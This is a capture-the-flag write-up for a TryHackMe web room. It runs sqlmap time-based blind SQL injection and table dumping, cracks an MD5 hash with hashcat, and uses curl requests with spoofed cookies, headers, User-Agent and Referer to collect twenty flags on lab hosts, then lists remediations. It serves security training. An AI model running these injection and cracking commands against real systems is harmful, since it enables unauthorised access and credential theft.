# CTF Collection Vol.2 - TryHackMe (Medium)

**Techniques:** Multi-layer encoding, HTML/header/cookie disclosure, blind SQL injection,
offline hash cracking, User-Agent/Referer spoofing, client-side JS/image tricks

## Overview

An Easter egg hunt across two hosts: one hides a short encoding puzzle and a SQL injection
in a login form, the other strings together twenty small web quirks - spoofed headers,
cookies, hidden JS, trivial puzzles - each gating a flag behind a specific request.

## Host 1 (10.114.188.190): Encoding Puzzle & SQL Injection

```bash
nmap -sC -sV -Pn 10.114.188.190
```

```
22/tcp open  ssh     OpenSSH 5.9p1 Debian 5ubuntu1.10
80/tcp open  http    Apache httpd 2.2.22 (Ubuntu)
```

Just SSH and an old Apache/PHP box - the web server is the whole attack surface.

`robots.txt` disallows one long URL-encoded Base64 blob. Decoding it once gives the first flag
directly; the decoded text hides a second blob that takes several rounds of URL-decode +
Base64-decode stacked on each other:

```fish
set s "<encoded blob from robots.txt>"

for i in 1 2 3 4 5
    set s (printf '%s' "$s" \
        | python3 -c "import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read()))" \
        | tr -d ' ' | base64 -d 2>/dev/null)
    echo "=== Layer $i ===" ; echo "$s"
end
```

Five layers down it resolves to a path, `/DesKel_secret_base`, which serves the second flag.

```
Easter 1: THM{REDACTED}
Easter 2: THM{REDACTED}
```

Gobuster turns up a `/login` page. Viewing source (`Ctrl+U`) instead of the rendered page shows
a flag sitting in an HTML comment:

```
Easter 3: THM{REDACTED}
```

The login form is also injectable. A captured request handed to `sqlmap` confirms a time-based
blind SQLi on `username`:

```bash
sqlmap -r raw_request.txt --current-db
```

```
Parameter: username (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)

current database: 'THM_f0und_m3'
```

Walking the database down to a table and column gives the next flag directly:

```bash
sqlmap -r raw_request.txt -D THM_f0und_m3 --tables
sqlmap -r raw_request.txt -D THM_f0und_m3 -T nothing_inside -C Easter_4 --sql-query "select Easter_4 from nothing_inside"
```

```
Easter 4: THM{REDACTED}
```

A second table, `user`, holds one real MD5 hash and one decoy string. Cracking the hash offline
and logging in with it gets the last flag on this host:

```bash
hashcat -m 0 [MD5 hash] rockyou.txt --force
curl -s -d "username=DesKel&password=[CRACKED]&submit=submit" http://10.114.188.190/login/ | grep Easter
```

```
Easter 5: THM{REDACTED}
```

**Why this works:** unsanitised input in the SQL query plus a timing side-channel gave `sqlmap`
a working blind oracle; the password behind the dumped hash was weak enough to crack in seconds.

## Host 2 (10.113.170.117): HTTP & Client-Side Tricks

A single page that reveals different content depending on what the client sends. None of these
are real vulnerabilities by themselves - the room is showing how much an app can end up trusting
the client.

A custom response header leaks a flag outright:

```bash
curl -s 10.113.170.117 -D header.txt
```

```
Busted: Hey, you found me, take this Easter 6: THM{REDACTED}
```

The same response sets `Invited=0` as a cookie. Flipping it before the next request unlocks the
page's real content:

```bash
curl -s --cookie "Invited=1" http://10.113.170.117/ | grep "easter 7"
```

The homepage also checks the User-Agent, refusing anything but a specific mobile Safari string:

```bash
curl -s --user-agent "Mozilla/5.0 (iPhone; CPU iPhone OS 13_1_2 like Mac OS X) Safari/604.1" http://10.113.170.117/ | grep "Easter 8"
```

A `/ready/` page meta-refreshes to a dead end, but its real flag sits in an HTML comment that
never renders:

```bash
curl -s http://10.113.170.117/ready/
```

`/free_sub/` only hands out its flag if the request claims to come from TryHackMe:

```bash
curl -s --referer "tryhackme.com" http://10.113.170.117/free_sub/
```

A dropdown menu is validated server-side against more values than it actually renders - posting
`dinner=egg`, a value that isn't one of the listed options, gets the flag:

```bash
curl -s -d "dinner=egg" http://10.113.170.117/ | grep menu -B 1
```

```
Easter 9 / 10 / 11: THM{REDACTED}
```

A linked `jquery-9.1.2.js` carries a flag as a plain hex string, decodable without ever running
the script:

```bash
curl -s http://10.113.170.117/jquery-9.1.2.js
```

```python
bytes.fromhex("4561737465722031322069732054484d7b...7d").decode()
```

Following `/ready/`'s actual redirect target (rather than the dead end it displays) gives another
flag:

```bash
curl -s http://10.113.170.117/ready/gone.php
```

```
Easter 12 / 13: THM{REDACTED}
```

A separate flag is shipped as a Base64 blob that decodes to a PNG, not text - rendering it in
CyberChef (`From_Base64` → `Render_Image`) reveals it visually.

```
Easter 14: THM{REDACTED}
```

`/game1/` "hashes" whatever's submitted and prints numeric hints alongside it. Submitting the
alphabet as a known-plaintext probe shows the hash is just a per-character offset, which reverses
the hints back into the real answer:

```bash
curl -d "answer=GameOver" http://10.113.170.117/game1/
```

```
Easter 15: THM{REDACTED}
```

`/game2/` asks for three buttons to be pressed "simultaneously" - impossible through the UI, but
trivial by just submitting all three form fields in one POST:

```bash
curl -d "button1=button1&button2=button2&button3=button3" http://10.113.170.117/game2/
```

```
Easter 16: THM{REDACTED}
```

A button's `onclick` handler holds a long binary string decoded at runtime - lifting it from the
page source and decoding it offline skips the UI entirely:

```python
print(bytes.fromhex(hex(int(b, 2))[2:]).decode())
```

```
Easter 17: THM{REDACTED}
```

The homepage also checks for a custom header no browser sends by default:

```bash
curl -s -H "egg: Yes" http://10.113.170.117/ | grep -i "Easter 18"
```

`/small` serves a PNG far too tiny to read at its displayed size - opening it at full resolution
shows the flag drawn as text:

```bash
wget http://10.113.170.117/small
```

```
Easter 19: THM{REDACTED}
```

Finally, a page hands out a plaintext username/password pair and dares you to use it:

```bash
curl -s -d "username=DesKel&password=heIsDumb" http://10.113.170.117/
```

```
Easter 20: THM{REDACTED}
```

**Why this works:** every check here is enforced against something the client fully controls -
cookies, headers, User-Agent, Referer, hidden form fields - or relies on client-side encoding
instead of actually keeping anything secret server-side.

## Root Cause & Remediation

- **SQL injection + weak password** - unparameterised query, cracked unsalted MD5. Fix:
  prepared statements, salted slow hashing (bcrypt/argon2), rate-limited logins.
- **Secrets in client-visible locations** - HTML comments, headers, linked JS, `robots.txt`.
  Fix: never put sensitive data anywhere the client can read it.
- **Client-supplied values treated as access control** - cookies, UA, Referer, custom headers.
  Fix: these aren't authentication; enforce real decisions server-side.
- **No server-side allow-list validation** - dropdown/button values trusted as submitted.
  Fix: validate against an explicit allow-list regardless of what the HTML offers.
- **Obfuscation used as "protection"** - hex/binary encoding, a toy cipher. Fix: obfuscation
  isn't a control; secrets belong server-side.
